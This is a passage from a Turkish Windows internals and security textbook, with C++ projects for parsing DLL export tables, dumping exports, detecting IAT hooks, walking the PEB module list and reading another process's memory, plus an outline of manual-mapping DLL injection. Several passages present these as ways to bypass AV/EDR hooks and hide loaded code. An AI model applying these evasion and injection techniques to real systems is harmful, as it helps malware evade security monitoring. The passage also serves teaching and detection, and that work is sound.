Telefon rehberine isim yazıp numara bulmak gibi. `GetProcAddress` = DLL'in export tablosunda ismi arayıp fonksiyonun bellek adresini döndürmek.

### 🏭 Proje: Kendi GetProcAddress'imizi Yazalım

Bu proje çok önemli — `GetProcAddress`'i **kendimiz** yazarak, export tablosunun nasıl çalıştığını gerçekten anlayacaksın. Ayrıca bu teknik, AV/EDR hook tespitinde ve Bölüm 30'daki direct syscall konusunda karşına çıkacak.

```cpp
// custom_getprocaddress.cpp
// Derleme: cl /EHsc /W4 /std:c++17 custom_getprocaddress.cpp
//
// Kendi GetProcAddress implementasyonumuz.
// Windows'un GetProcAddress'ini kullanmadan,
// DLL'in export tablosunu manuel parse ederek fonksiyon adresi buluyoruz.
//
// NEDEN ÖNEMLİ: AV/EDR GetProcAddress'e hook atabilir.
// Bu teknikle hook'u atlatabiliriz (veya savunma tarafı olarak:
// bu tekniğin kullanıldığını tespit edebiliriz).

#include <Windows.h>
#include <iostream>
#include <string>

// ─── Manuel Export Table Parse ───
// hModule  : DLL'in base adresi (LoadLibrary'den dönen HMODULE)
// funcName : Aranacak fonksiyon adı
// Dönüş   : Fonksiyonun gerçek adresi (FARPROC)
//
// Algoritma:
// 1. DLL'in PE header'ını bul (DOS Header → e_lfanew → NT Headers)
// 2. DataDirectory[0]'dan Export Directory'yi bul
// 3. AddressOfNames tablosunu tara, ismi bul
// 4. Ordinal tablosundan indeks al
// 5. AddressOfFunctions'dan adresi al
FARPROC ManualGetProcAddress(HMODULE hModule, const char* funcName) {
    // hModule aslında DLL'in bellekteki base adresidir
    auto* base = reinterpret_cast<uint8_t*>(hModule);
    
    // 1) DOS Header
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return nullptr;
    
    // 2) NT Headers
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return nullptr;
    
    // 3) Export Directory — DataDirectory[0]
    auto& exportEntry = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (exportEntry.VirtualAddress == 0) return nullptr; // Export tablosu yok
    
    auto* exportDir = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(
        base + exportEntry.VirtualAddress
    );
    
    // 4) Üç tabloyu al
    // AddressOfNames → fonksiyon isimleri (RVA dizisi)
    // AddressOfNameOrdinals → her ismin ordinal değeri
    // AddressOfFunctions → her ordinal'in fonksiyon adresi (RVA)
    auto* nameRvas = reinterpret_cast<DWORD*>(
        base + exportDir->AddressOfNames
    );
    auto* ordinals = reinterpret_cast<WORD*>(
        base + exportDir->AddressOfNameOrdinals
    );
    auto* funcRvas = reinterpret_cast<DWORD*>(
        base + exportDir->AddressOfFunctions
    );
    
    // 5) İsim tablosunda ara
    for (DWORD i = 0; i < exportDir->NumberOfNames; i++) {
        const char* currentName = reinterpret_cast<const char*>(
            base + nameRvas[i]
        );
        
        // strcmp ile karşılaştır (case-sensitive!)
        if (strcmp(currentName, funcName) == 0) {
            // Bulduk! Ordinal üzerinden gerçek adresi al:
            WORD ordinal = ordinals[i];
            DWORD funcRva = funcRvas[ordinal];
            
            // Forwarder kontrolü:
            // Eğer funcRva, export section'ının İÇİNDE kalıyorsa → forwarder
            if (funcRva >= exportEntry.VirtualAddress && 
                funcRva < exportEntry.VirtualAddress + exportEntry.Size) {
                // Bu bir forwarder string'i: "NTDLL.RtlAllocateHeap" gibi
                // Basitlik için şimdilik nullptr dönelim
                // Gerçek implementasyonda: string'i parse et,
                // hedef DLL'i yükle, fonksiyonu orada ara
                std::cout << "  [!] Forwarder tespit edildi: " 
                          << reinterpret_cast<const char*>(base + funcRva) 
                          << std::endl;
                return nullptr;
            }
            
            return reinterpret_cast<FARPROC>(base + funcRva);
        }
    }
    
    return nullptr; // Bulunamadı
}

int main() {
    std::cout << "=== Manuel GetProcAddress Demo ===" << std::endl;
    
    // ── Test 1: kernel32.dll'den VirtualAlloc bul ──
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    
    auto pVirtualAlloc = ManualGetProcAddress(hKernel32, "VirtualAlloc");
    auto pVirtualAllocReal = reinterpret_cast<FARPROC>(
        GetProcAddress(hKernel32, "VirtualAlloc")
    );
    
    std::cout << "\n[kernel32.dll] VirtualAlloc:" << std::endl;
    std::cout << "  Manuel  : 0x" << std::hex << pVirtualAlloc << std::endl;
    std::cout << "  Windows : 0x" << std::hex << pVirtualAllocReal << std::endl;
    std::cout << "  Eslesme : " 
              << (pVirtualAlloc == pVirtualAllocReal ? "EVET ✓" : "HAYIR ✗") 
              << std::endl;
    
    // ── Test 2: ntdll.dll'den NtCreateFile bul ──
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    
    auto pNtCreateFile = ManualGetProcAddress(hNtdll, "NtCreateFile");
    auto pNtCreateFileReal = reinterpret_cast<FARPROC>(
        GetProcAddress(hNtdll, "NtCreateFile")
    );
    
    std::cout << "\n[ntdll.dll] NtCreateFile:" << std::endl;
    std::cout << "  Manuel  : 0x" << std::hex << pNtCreateFile << std::endl;
    std::cout << "  Windows : 0x" << std::hex << pNtCreateFileReal << std::endl;
    std::cout << "  Eslesme : " 
              << (pNtCreateFile == pNtCreateFileReal ? "EVET ✓" : "HAYIR ✗") 
              << std::endl;
    
    // ── Test 3: Bulunamadığını kontrol ──
    auto pFake = ManualGetProcAddress(hKernel32, "BuFonksiyonYok12345");
    std::cout << "\n[kernel32.dll] BuFonksiyonYok12345:" << std::endl;
    std::cout << "  Sonuc   : " << (pFake ? "BULUNDU (hata!)" : "BULUNAMADI ✓") 
              << std::endl;
    
    // ── Test 4: Manuel çözümlenen fonksiyonu gerçekten çağır ──
    if (pVirtualAlloc) {
        using VirtualAlloc_t = LPVOID(WINAPI*)(LPVOID, SIZE_T, DWORD, DWORD);
        auto fnVAlloc = reinterpret_cast<VirtualAlloc_t>(pVirtualAlloc);
        
        // 4 KB bellek ayır
        void* mem = fnVAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, 
                             PAGE_READWRITE);
        if (mem) {
            std::cout << "\n[+] Manuel cozumlenen VirtualAlloc ile bellek ayrildi: 0x" 
                      << std::hex << mem << std::endl;
            
            // Belleğe veri yaz
            const char* msg = "Manuel GetProcAddress calisiyor!";
            memcpy(mem, msg, strlen(msg) + 1);
            std::cout << "[+] Bellekteki veri: " 
                      << static_cast<const char*>(mem) << std::endl;
            
            VirtualFree(mem, 0, MEM_RELEASE);
            std::cout << "[+] Bellek serbest birakildi." << std::endl;
        }
    }
    
    return 0;
}
```

---

## 11.5 — 🏭 Proje: DLL Export Dumper — Herhangi Bir DLL'in Tüm Fonksiyonlarını Listele

Sektörde reverse engineering yaparken en sık yapılan işlerden biri: bir DLL'in export ettiği tüm fonksiyonları listelemek. `dumpbin /exports` yerine kendi aracımızı yazıyoruz:

```cpp
// dll_export_dumper.cpp
// Derleme: cl /EHsc /W4 /std:c++17 dll_export_dumper.cpp
// Kullanım: dll_export_dumper.exe ntdll.dll
//           dll_export_dumper.exe C:\Windows\System32\kernel32.dll

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <string>
#include <vector>
#include <algorithm>

struct ExportedFunction {
    std::string name;
    DWORD ordinal;
    DWORD rva;
    std::string forwardTarget; // boşsa forwarder değil
};

std::vector<ExportedFunction> DumpExports(const char* dllPath) {
    std::vector<ExportedFunction> exports;
    
    // DONT_RESOLVE_DLL_REFERENCES: DLL'i yükle ama DllMain çağırma,
    // import'ları çözümleme. Sadece dosyayı belleğe map et.
    // Bu bayrak olmadan zararlı bir DLL'in DllMain'i çalışabilir!
    HMODULE hMod = LoadLibraryExA(dllPath, nullptr, 
                                   DONT_RESOLVE_DLL_REFERENCES);
    if (!hMod) {
        std::cerr << "DLL yuklenemedi: " << dllPath << std::endl;
        return exports;
    }
    
    auto* base = reinterpret_cast<uint8_t*>(hMod);
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    
    auto& expEntry = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (expEntry.VirtualAddress == 0) {
        FreeLibrary(hMod);
        return exports;
    }
    
    auto* expDir = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(
        base + expEntry.VirtualAddress
    );
    
    auto* funcRvas = reinterpret_cast<DWORD*>(base + expDir->AddressOfFunctions);
    auto* nameRvas = reinterpret_cast<DWORD*>(base + expDir->AddressOfNames);
    auto* ordinals = reinterpret_cast<WORD*>(base + expDir->AddressOfNameOrdinals);
    
    // Tüm named export'ları topla
    for (DWORD i = 0; i < expDir->NumberOfNames; i++) {
        ExportedFunction fn;
        fn.name = reinterpret_cast<const char*>(base + nameRvas[i]);
        fn.ordinal = ordinals[i] + expDir->Base;
        fn.rva = funcRvas[ordinals[i]];
        
        // Forwarder kontrolü
        if (fn.rva >= expEntry.VirtualAddress && 
            fn.rva < expEntry.VirtualAddress + expEntry.Size) {
            fn.forwardTarget = reinterpret_cast<const char*>(base + fn.rva);
        }
        
        exports.push_back(fn);
    }
    
    FreeLibrary(hMod);
    return exports;
}

int main(int argc, char* argv[]) {
    const char* target = argc > 1 ? argv[1] : "ntdll.dll";
    
    std::cout << "\n=== DLL Export Dumper ===" << std::endl;
    std::cout << "Hedef: " << target << "\n" << std::endl;
    
    auto exports = DumpExports(target);
    
    if (exports.empty()) {
        std::cout << "Export bulunamadi veya DLL acılamadi." << std::endl;
        return 1;
    }
    
    // Sıralı yazdır
    std::sort(exports.begin(), exports.end(), 
              [](const auto& a, const auto& b) { return a.name < b.name; });
    
    // Ntdll'de syscall stub'larını say (Nt* ve Zw* prefix'li fonksiyonlar)
    int ntCount = 0, zwCount = 0, totalForwarders = 0;
    
    std::cout << std::left << std::setw(6) << "ORD" 
              << std::setw(10) << "RVA"
              << std::setw(50) << "ISIM"
              << "NOTLAR" << std::endl;
    std::cout << std::string(80, '-') << std::endl;
    
    for (const auto& fn : exports) {
        std::cout << std::left << std::setw(6) << std::dec << fn.ordinal
                  << "0x" << std::hex << std::setw(8) << fn.rva << "  "
                  << std::setw(50) << fn.name;
        
        if (!fn.forwardTarget.empty()) {
            std::cout << "→ " << fn.forwardTarget;
            totalForwarders++;
        }
        
        // Syscall stub tespiti
        if (fn.name.substr(0, 2) == "Nt") ntCount++;
        if (fn.name.substr(0, 2) == "Zw") zwCount++;
        
        std::cout << std::endl;
    }
    
    std::cout << "\n--- Istatistikler ---" << std::endl;
    std::cout << "Toplam export : " << std::dec << exports.size() << std::endl;
    std::cout << "Forwarder     : " << totalForwarders << std::endl;
    std::cout << "Nt* fonksiyon : " << ntCount 
              << " (syscall stub adaylari)" << std::endl;
    std::cout << "Zw* fonksiyon : " << zwCount 
              << " (kernel-mode karsiliklari)" << std::endl;
    
    return 0;
}
```

---

## 11.6 — 🏭 Proje: IAT Hook Tespiti — Bir Process'in Hook'lanıp Hook'lanmadığını Kontrol Et

Bu proje, bir process'in IAT'sinin değiştirilip değiştirilmediğini kontrol eder. AV/EDR'lar fonksiyonları hook'lar — bu araç o hook'ları tespit eder:

```cpp
// iat_hook_detector.cpp
// Derleme: cl /EHsc /W4 /std:c++17 iat_hook_detector.cpp
//
// Bu araç, mevcut process'in IAT'sindeki adreslerin
// hedef DLL'in adres aralığında olup olmadığını kontrol eder.
// Eğer IAT'deki adres, beklenen DLL dışına işaret ediyorsa → HOOK!

#include <Windows.h>
#include <iostream>
#include <string>
#include <Psapi.h>

#pragma comment(lib, "psapi.lib")

struct ModuleRange {
    uintptr_t base;
    uintptr_t end;
    std::string name;
};

// Yüklü modüllerin adres aralıklarını topla
std::vector<ModuleRange> GetModuleRanges() {
    std::vector<ModuleRange> ranges;
    HMODULE mods[1024];
    DWORD needed;
    
    if (EnumProcessModules(GetCurrentProcess(), mods, sizeof(mods), &needed)) {
        int count = needed / sizeof(HMODULE);
        for (int i = 0; i < count; i++) {
            MODULEINFO info{};
            char name[MAX_PATH];
            
            GetModuleInformation(GetCurrentProcess(), mods[i], 
                                  &info, sizeof(info));
            GetModuleFileNameA(mods[i], name, MAX_PATH);
            
            // Sadece dosya adını al (yol olmadan)
            std::string fullName = name;
            auto pos = fullName.find_last_of("\\/");
            std::string shortName = (pos != std::string::npos) ? 
                                     fullName.substr(pos + 1) : fullName;
            
            ranges.push_back({
                reinterpret_cast<uintptr_t>(info.lpBaseOfDll),
                reinterpret_cast<uintptr_t>(info.lpBaseOfDll) + info.SizeOfImage,
                shortName
            });
        }
    }
    return ranges;
}

// Verilen adres hangi modülde?
std::string WhichModule(uintptr_t addr, const std::vector<ModuleRange>& ranges) {
    for (const auto& r : ranges) {
        if (addr >= r.base && addr < r.end) return r.name;
    }
    return "BILINMEYEN";
}

void CheckIATHooks() {
    auto ranges = GetModuleRanges();
    
    // Mevcut process'in PE header'ına eriş
    auto* base = reinterpret_cast<uint8_t*>(GetModuleHandle(nullptr));
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    
    auto& impEntry = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (impEntry.VirtualAddress == 0) {
        std::cout << "Import tablosu yok." << std::endl;
        return;
    }
    
    auto* desc = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(
        base + impEntry.VirtualAddress
    );
    
    int hookCount = 0;
    
    while (desc->Name != 0) {
        const char* dllName = reinterpret_cast<const char*>(base + desc->Name);
        
        // Beklenen DLL'in adres aralığını bul
        HMODULE hExpected = GetModuleHandleA(dllName);
        MODULEINFO expectedInfo{};
        if (hExpected) {
            GetModuleInformation(GetCurrentProcess(), hExpected, 
                                  &expectedInfo, sizeof(expectedInfo));
        }
        
        uintptr_t expectedBase = reinterpret_cast<uintptr_t>(
            expectedInfo.lpBaseOfDll
        );
        uintptr_t expectedEnd = expectedBase + expectedInfo.SizeOfImage;
        
        // IAT girişlerini kontrol et
        auto* ilt = reinterpret_cast<IMAGE_THUNK_DATA64*>(
            base + (desc->OriginalFirstThunk ? desc->OriginalFirstThunk 
                                              : desc->FirstThunk)
        );
        auto* iat = reinterpret_cast<IMAGE_THUNK_DATA64*>(
            base + desc->FirstThunk
        );
        
        while (ilt->u1.AddressOfData != 0) {
            uintptr_t funcAddr = static_cast<uintptr_t>(iat->u1.Function);
            
            // Fonksiyon adı (mümkünse)
            std::string funcName = "?";
            if (!(ilt->u1.Ordinal & IMAGE_ORDINAL_FLAG64)) {
                auto* hint = reinterpret_cast<IMAGE_IMPORT_BY_NAME*>(
                    base + static_cast<DWORD>(ilt->u1.AddressOfData)
                );
                funcName = hint->Name;
            }
            
            // Adres beklenen DLL'in içinde mi?
            if (funcAddr < expectedBase || funcAddr >= expectedEnd) {
                std::string actualMod = WhichModule(funcAddr, ranges);
                
                std::cout << "  [HOOK!] " << dllName << "!" << funcName 
                          << "\n          Beklenen: " << dllName 
                          << " (0x" << std::hex << expectedBase << ")"
                          << "\n          Gercek  : " << actualMod 
                          << " (0x" << std::hex << funcAddr << ")"
                          << std::endl;
                hookCount++;
            }
            
            ilt++;
            iat++;
        }
        
        desc++;
    }
    
    if (hookCount == 0) {
        std::cout << "\n[OK] IAT hook tespit edilmedi." << std::endl;
    } else {
        std::cout << "\n[!] " << std::dec << hookCount 
                  << " IAT hook tespit edildi!" << std::endl;
    }
}

int main() {
    std::cout << "=== IAT Hook Dedektoru ===" << std::endl;
    std::cout << "Process: " << GetCurrentProcessId() << "\n" << std::endl;
    
    CheckIATHooks();
    
    return 0;
}
```

---

## 11.7 — Manual Mapping Kavramı (Teorik)

### 🏘️ Köylü Mantığı

Normal yoldan bir DLL yüklediğinizde (`LoadLibrary`), Windows bunu kaydeder — "şu process şu DLL'i yükledi" diye bir liste tutar. Güvenlik yazılımları bu listeyi okuyarak ne yüklediğinizi bilir.

Manual mapping ise **kayıt dışı** yükleme gibidir. DLL'i kendiniz belleğe kopyalar, kendiniz import'ları çözersiniz, kendiniz relocation yaparsınız. Windows'un modül listesinde bu DLL **görünmez**.

### 🔬 Kompakt Teknik Özet

Manual mapping adımları (kavramsal — savunma perspektifinden bilmek gerekir):

```
1. DLL dosyasını diskten oku (ReadFile ile raw byte'lar)
2. PE header'ını parse et (Bölüm 10'daki parser)
3. Hedef process'te bellek ayır (VirtualAllocEx)
4. Section'ları doğru RVA'lara kopyala (WriteProcessMemory)
5. Import tablosunu çöz (LoadLibrary + GetProcAddress ile)
6. Base relocation uygula (delta hesapla, mutlak adresleri düzelt)
7. DllMain'i çağır (CreateRemoteThread ile) 
8. PE header'ını bellekten sil (izleri temizle)
```

> **🔴 Neden bilmelisin?** Çünkü game cheat'leri, bazı malware aileleri ve injection framework'leri bu tekniği kullanır. Bölüm 27'deki EDR simülatörümüz, yüklü modül listesinde olmayan kod çalıştırılmasını tespit edecek — bunun için manual mapping'in ne olduğunu bilmen gerekiyor.

> **Savunma:** `NtQueryVirtualMemory` ile process'in tüm bellek bölgelerini tarayabilir, `MEM_IMAGE` bayraklı ama modül listesinde olmayan bölgeleri tespit edebilirsin.

---

## 11.8 — Bölüm Özeti

| Kavram | Öğrenme | Proje |
|--------|---------|-------|
| LoadLibrary / GetProcAddress | Runtime DLL yükleme mekanizması | `runtime_dll_loader.cpp` |
| DLL Search Order | Hijacking saldırı yüzeyi | `dll_hijack_checker.cpp` |
| Export Table parsing | GetProcAddress'in iç mantığı | `custom_getprocaddress.cpp` |
| Export dumping | DLL analizi | `dll_export_dumper.cpp` |
| IAT Hook tespiti | Güvenlik analizi | `iat_hook_detector.cpp` |
| Manual Mapping | Kavramsal — savunma perspektifi | Bölüm 27'de EDR tarafında |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "DLL Spy" — Hedef Process'in Kullandığı Tüm DLL'leri İzle (Orta)

`CreateToolhelp32Snapshot` ile belirtilen bir process'in:
- Yüklü tüm DLL'lerini listele (isim + base adres + boyut)
- Her DLL'in export sayısını göster
- Sonuçları bir `.txt` dosyasına kaydet
- Bonus: 5 saniyede bir yeniden tara, yeni yüklenen DLL'leri `[YENİ]` olarak işaretle

### Ödev 2: "API Monitor Lite" — Belirli Fonksiyonların Çağrılma Anını Yakala (İleri)

Bu ödev Bölüm 27'ye hazırlık niteliğindedir:
- Kendi process'inde `kernel32.dll!CreateFileW` fonksiyonuna **inline hook** at
- Hook fonksiyonun içinde: dosya adını konsola yazdır, sonra orijinal fonksiyonu çağır
- Programın geri kalanı normal çalışmaya devam etsin
- İpucu: Orijinal fonksiyonun ilk 5-8 byte'ını kaydet, JMP talimatıyla kendi fonksiyonuna yönlendir, işin sonunda orijinal byte'ları geri koy ve çağır

### Ödev 3: "PE Security Scanner" — Toplu Güvenlik Taraması (İleri)

Verilen bir dizindeki **tüm** `.exe` ve `.dll` dosyalarını tara:
- ASLR aktif mi?
- DEP/NX aktif mi?
- CFG aktif mi?
- RWX section var mı?
- Import tablosu şüpheli mi? (sadece LoadLibraryA + GetProcAddress varsa uyar)
- Sonuçları tablo formatında göster, sorunlu dosyaları kırmızı işaretle

### Proje: "Import Reconstructor" (Kısım II Ünite Projesine Katkı)

Bölüm 10'daki PE parser'ı genişleterek, herhangi bir PE dosyasının:
1. Tüm import'larını listele (DLL + fonksiyon + hint)
2. Tüm export'larını listele (isim + ordinal + RVA + forwarder)
3. IAT ve ILT'yi karşılaştırarak hook olup olmadığını tespit et
4. Bölüm 12'deki Process Inspector'a entegre edilebilecek modüler bir sınıf olarak yaz

---

*Sonraki Bölüm: **Bölüm 12 — Process & Thread Mimarisi: EPROCESS, KTHREAD, PEB, TEB, Handle Table ve C++ ile Okuma***


# BÖLÜM 12: Process & Thread Mimarisi — EPROCESS, PEB, TEB ve Sistem Manipülasyonu

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Bir process'i anlamak istiyorsan PEB'ini oku. Bir process'i kontrol etmek istiyorsan belleğine yaz."*

---

## 12.0 — Bu Bölümde Ne Öğreneceksin?

Bu bölüm **aktif manipülasyon** ağırlıklıdır. Sadece okumayacağız — process belleğine yazacağız, başka process'lere kod enjekte edeceğiz, PEB'i manipüle edeceğiz, thread'leri kontrol edeceğiz. Her proje sistemi gerçekten değiştiren, "iş yapan" koddur.

> [!NOTE] **Modern C++ Disiplini**
> Bu bölümdeki kod örneklerinde eğitim amacıyla bazı raw `HANDLE` kullanımları göreceksiniz — çünkü API mekanizmasını açıkça göstermek istiyoruz. **Production kodunda** tüm handle'ları Bölüm 8'deki `WinHandle` RAII wrapper'ı veya Bölüm 19'daki `win_raii.hpp` ile sarmalayın. Exception fırlatılsa bile kaynak sızıntısı olmamalıdır.

> **Ön Koşullar:** Bölüm 3 (Assembly), 4 (Stack), 8 (Windows API), 9 (Mimari)

---

## 12.1 — Process Nedir? (Kompakt)

### 🏘️ Köylü Mantığı

Process = fabrika. Thread = fabrikadaki işçi. Fabrika binanın kendisidir (bellek alanı, kaynaklar), işçiler de içinde iş yapan varlıklardır. Bir fabrikada birden fazla işçi olabilir, ama her işçi aynı fabrikanın kaynaklarını paylaşır.

### 🔬 Kernel Tarafı — EPROCESS (Kompakt)

Her process kernel'de bir `EPROCESS` yapısı ile temsil edilir. Bu yapı ~1000 byte civarıdır ve yüzlerce alan içerir. Kritik olanlar:

| Alan | Offset (Win10 22H2) | Anlam |
|------|---------------------|-------|
| `UniqueProcessId` | +0x440 | PID |
| `ActiveProcessLinks` | +0x448 | Tüm process'leri birbirine bağlayan çift yönlü linked list |
| `ImageFileName` | +0x5A8 | Process adı (15 karakter, null-terminated) |
| `Peb` | +0x550 | User-mode PEB adresi |
| `Token` | +0x4B8 | Güvenlik token'ı |
| `VadRoot` | +0x7D8 | Virtual Address Descriptor ağacının kökü |

> **Not:** Offset'ler Windows sürümüne göre değişir. Güncel offset'ler için: vergiliusproject.com

### 🔬 User-Mode Tarafı — PEB (Process Environment Block)

PEB, user-mode'dan erişilebilen process bilgi yapısıdır. `fs:[0x30]` (x86) veya `gs:[0x60]` (x64) ile erişilir.

**PEB'in kritik alanları:**

| Alan | Offset (x64) | Ne İşe Yarar |
|------|-------------|--------------|
| `BeingDebugged` | +0x002 | Debugger altında mı? |
| `ImageBaseAddress` | +0x010 | EXE'nin base adresi |
| `Ldr` | +0x018 | Yüklü modül listesi (PEB_LDR_DATA) |
| `ProcessParameters` | +0x020 | Komut satırı, environment, working directory |
| `NtGlobalFlag` | +0x0BC | Debug bayrakları |
| `ProcessHeap` | +0x030 | Varsayılan heap adresi |

---

## 12.2 — 🏭 Proje: PEB'den Yüklü Modülleri Okuma (API Kullanmadan)

Bu proje `CreateToolhelp32Snapshot` veya `EnumProcessModules` **kullanmaz**. Doğrudan PEB'in içindeki `InMemoryOrderModuleList` linked list'ini gezerek modülleri okur. Bu teknik, AV/EDR'ların izlediği API'leri atlatır:

```cpp
// peb_module_walker.cpp
// Derleme: cl /EHsc /W4 peb_module_walker.cpp
//
// PEB → Ldr → InMemoryOrderModuleList zincirini gezerek
// yüklü tüm modülleri WinAPI kullanmadan listeler.
// Bu teknik anti-analysis ve evasion'da sıkça kullanılır.
// Savunma tarafı bu tekniği bilmek ZORUNDADIR.

#include <Windows.h>
#include <winternl.h> // PEB, TEB, PEB_LDR_DATA tanımları
#include <iostream>
#include <iomanip>

// winternl.h'deki tanımlar yetersiz, kendi yapılarımızı tanımlıyoruz:
typedef struct _MY_LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;                    // Modülün base adresi
    PVOID EntryPoint;                 // DllMain adresi
    ULONG SizeOfImage;                // Modül boyutu
    UNICODE_STRING FullDllName;       // Tam yol (ör: C:\Windows\System32\ntdll.dll)
    UNICODE_STRING BaseDllName;       // Sadece dosya adı (ör: ntdll.dll)
    // ... daha fazla alan var ama bunlar yeterli
} MY_LDR_DATA_TABLE_ENTRY;

int main() {
    std::cout << "=== PEB Module Walker (API-Free) ===" << std::endl;
    std::cout << "Hicbir Windows API cagirilmadan modüller listeleniyor...\n" 
              << std::endl;
    
    // ── PEB'e erişim: __readgsqword ile GS segment register'ından oku ──
    // x64'te GS:[0x60] → PEB pointer
    // Bu bir intrinsic — compiler doğrudan assembly üretir, API çağrısı yok
#ifdef _M_X64
    auto* peb = reinterpret_cast<PEB*>(__readgsqword(0x60));
#else
    auto* peb = reinterpret_cast<PEB*>(__readfsdword(0x30));
#endif
    
    std::cout << "PEB Adresi       : 0x" << std::hex << peb << std::endl;
    std::cout << "ImageBase        : 0x" << peb->Reserved3[1] << std::endl;
    std::cout << "BeingDebugged    : " 
              << (peb->BeingDebugged ? "EVET (debugger algilandi!)" : "HAYIR") 
              << std::endl;
    
    // ── Ldr yapısına eriş ──
    auto* ldr = peb->Ldr;
    
    // InMemoryOrderModuleList: çift yönlü linked list
    // Her düğüm bir LDR_DATA_TABLE_ENTRY yapısının InMemoryOrderLinks alanına işaret eder
    // Gerçek entry'yi bulmak için CONTAINING_RECORD makrosu kullanılır
    auto* head = &ldr->InMemoryOrderModuleList;
    auto* current = head->Flink; // İlk girişe atla
    
    int index = 0;
    std::cout << "\n" << std::left 
              << std::setw(4) << "#"
              << std::setw(18) << "BASE ADRES"
              << std::setw(12) << "BOYUT"
              << "MODUL ADI" << std::endl;
    std::cout << std::string(70, '-') << std::endl;
    
    while (current != head) {
        // CONTAINING_RECORD: LIST_ENTRY'den kapsayan struct'ın başlangıcını bul
        // current → InMemoryOrderLinks alanına işaret ediyor
        // Bu alandan geriye giderek LDR_DATA_TABLE_ENTRY'nin başını buluyoruz
        auto* entry = CONTAINING_RECORD(
            current, MY_LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks
        );
        
        // DLL adını UNICODE_STRING'den okuyalım
        // UNICODE_STRING: { Length, MaximumLength, Buffer }
        // Buffer → UTF-16 karakter dizisi
        std::wstring dllName(
            entry->BaseDllName.Buffer, 
            entry->BaseDllName.Length / sizeof(WCHAR)
        );
        
        std::wcout << std::left
                   << std::setw(4) << std::dec << index
                   << L"0x" << std::hex << std::setw(16) << entry->DllBase
                   << std::dec << std::setw(12) << entry->SizeOfImage
                   << dllName << std::endl;
        
        current = current->Flink;
        index++;
    }
    
    std::cout << "\nToplam: " << std::dec << index << " modul" << std::endl;
    
    // ── Bonus: ntdll.dll'in base adresini PEB'den bul ──
    // ntdll her zaman InLoadOrder listesinin 2. elemanıdır (1. EXE'nin kendisi)
    current = ldr->InLoadOrderModuleList.Flink; // EXE
    current = current->Flink; // ntdll.dll
    
    auto* ntdllEntry = CONTAINING_RECORD(
        current, MY_LDR_DATA_TABLE_ENTRY, InLoadOrderLinks
    );
    
    std::cout << "\n[+] ntdll.dll (PEB'den, API'siz): 0x" 
              << std::hex << ntdllEntry->DllBase << std::endl;
    std::cout << "[+] ntdll.dll (GetModuleHandle) : 0x" 
              << std::hex << GetModuleHandleA("ntdll.dll") << std::endl;
    std::cout << "[+] Eslesme: " 
              << (ntdllEntry->DllBase == GetModuleHandleA("ntdll.dll") 
                  ? "EVET" : "HAYIR") << std::endl;
    
    return 0;
}
```

---

## 12.3 — TEB (Thread Environment Block)

TEB, her thread'e özel bilgileri barındırır. Her thread'in kendi TEB'i vardır.

**Kritik alanlar:**

| Alan | Offset (x64) | Ne İşe Yarar |
|------|-------------|--------------|
| `NtTib.ExceptionList` | +0x000 | SEH exception zinciri |
| `NtTib.StackBase` | +0x008 | Thread stack'in üst sınırı |
| `NtTib.StackLimit` | +0x010 | Thread stack'in alt sınırı |
| `NtTib.Self` | +0x030 | TEB'in kendi adresi |
| `ProcessEnvironmentBlock` | +0x060 | PEB pointer |
| `ClientId.UniqueProcess` | +0x040 | PID |
| `ClientId.UniqueThread` | +0x048 | TID |
| `LastErrorValue` | +0x068 | GetLastError() değeri |

```cpp
// TEB'e erişim (inline assembly gerekmez, intrinsic var):
auto* teb = reinterpret_cast<TEB*>(NtCurrentTeb());
// veya:
// auto* teb = reinterpret_cast<TEB*>(__readgsqword(0x30)); // x64

DWORD pid = HandleToULong(teb->ClientId.UniqueProcess);
DWORD tid = HandleToULong(teb->ClientId.UniqueThread);
// GetLastError()'un gerçek kaynağı: teb->LastErrorValue
```

---

## 12.4 — 🏭 Proje: Cross-Process Memory Reader/Writer

Bu proje **başka bir process'in** belleğini okur ve yazar. Game trainer'ların, debugger'ların ve memory scanner'ların temel mekanizmasıdır:

```cpp
// memory_manipulator.cpp
// Derleme: cl /EHsc /W4 /std:c++17 memory_manipulator.cpp
// Kullanım: YÖNETİCİ OLARAK ÇALIŞTIR!
//
// Bu araç hedef process'in belleğini okur, değiştirir ve izler.
// Game trainer, debugger ve security tool'ların temeli budur.

#include <Windows.h>
#include <TlHelp32.h>
#include <iostream>
#include <string>
#include <vector>
#include <iomanip>

// ── Process adından PID bul ──
DWORD FindProcessByName(const wchar_t* name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    
    DWORD pid = 0;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

// ── Bellek bölgelerini tara ve belirli bir değeri ara ──
